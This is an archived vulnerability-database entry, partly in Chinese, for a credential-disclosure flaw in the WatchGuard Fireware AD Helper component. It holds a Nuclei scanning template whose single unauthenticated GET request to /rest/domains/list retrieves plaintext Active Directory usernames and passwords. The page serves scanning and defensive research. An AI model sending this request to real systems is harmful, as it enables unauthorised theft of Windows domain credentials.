---
title: 'watchguard-credentials-disclosure: WatchGuard Fireware AD Helper Component - Credentials Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: WatchGuard Fireware AD Helper Component
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/watchguard-credentials-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/DrQfUQ0-6z-6gaTw5rOi4QAiSNjnEEujPonbKtMuhig1Lk7_t8MTQY2sEc8A8fRhKufqfAisnphtTHeazE0HppGLazBmnbUTbRz_6flSTW5OAt8mIk-vztw0I6MtXO1BeXttVhB0AQ
references:
- https://www.redteam-pentesting.de/de/advisories/rt-sa-2020-001/
- https://www.nmmapper.com/st/exploitdetails/48203/42481/watchguard-fireware-ad-helper-component-58510317-credential-disclosure/
- https://www.redteam-pentesting.de/en/advisories/rt-sa-2020-001/
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
- https://github.com/WadQamar10/Templates/blob/main/watchguard-credentials-disclosure.yaml
---

# watchguard-credentials-disclosure: WatchGuard Fireware AD Helper Component - Credentials Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DrQfUQ0-6z-6gaTw5rOi4QAiSNjnEEujPonbKtMuhig1Lk7_t8MTQY2sEc8A8fRhKufqfAisnphtTHeazE0HppGLazBmnbUTbRz_6flSTW5OAt8mIk-vztw0I6MtXO1BeXttVhB0AQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WatchGuard Fireware AD Helper Component
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WatchGuard Fireware Threat Detection and Response (TDR) service contains a credential-disclosure vulnerability in the AD Helper component that allows unauthenticated attackers to gain Active Directory credentials for a Windows domain in plaintext.

## PoC

```yaml
id: watchguard-credentials-disclosure

info:
  name: WatchGuard Fireware AD Helper Component - Credentials Disclosure
  author: gy741
  severity: critical
  description: WatchGuard Fireware Threat Detection and Response (TDR) service contains a credential-disclosure vulnerability in the AD Helper component that allows unauthenticated attackers to gain Active Directory credentials for a Windows domain in plaintext.
  reference:
    - https://www.exploit-db.com/exploits/48203
    - https://www.watchguard.com/wgrd-blog/tdr-ad-helper-credential-disclosure-vulnerability
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-288
  metadata:
    max-request: 1
  tags: watchguard,disclosure,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/rest/domains/list?sortCol=fullyQualifiedName&sortDir=asc"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"fullyQualifiedName"'
          - '"logonDomain"'
          - '"username"'
          - '"password"'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100e3c9e39fca63706301092c7259fb7b25425a0fe6b584cd3c4283b7d618617ab302201c896050cd726540eb8616dfceb5fc7eb6530ebdf29808232578e952f89d879d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_watchguard-credentials-disclosure-watchguard-fireware-ad-helper-component-credentials-disc.yaml`](../../pocs/2025/2025_watchguard-credentials-disclosure-watchguard-fireware-ad-helper-component-credentials-disc.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/watchguard-credentials-disclosure.yaml
- https://www.redteam-pentesting.de/de/advisories/rt-sa-2020-001/
- https://www.nmmapper.com/st/exploitdetails/48203/42481/watchguard-fireware-ad-helper-component-58510317-credential-disclosure/
- https://www.redteam-pentesting.de/en/advisories/rt-sa-2020-001/
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
- https://github.com/WadQamar10/Templates/blob/main/watchguard-credentials-disclosure.yaml
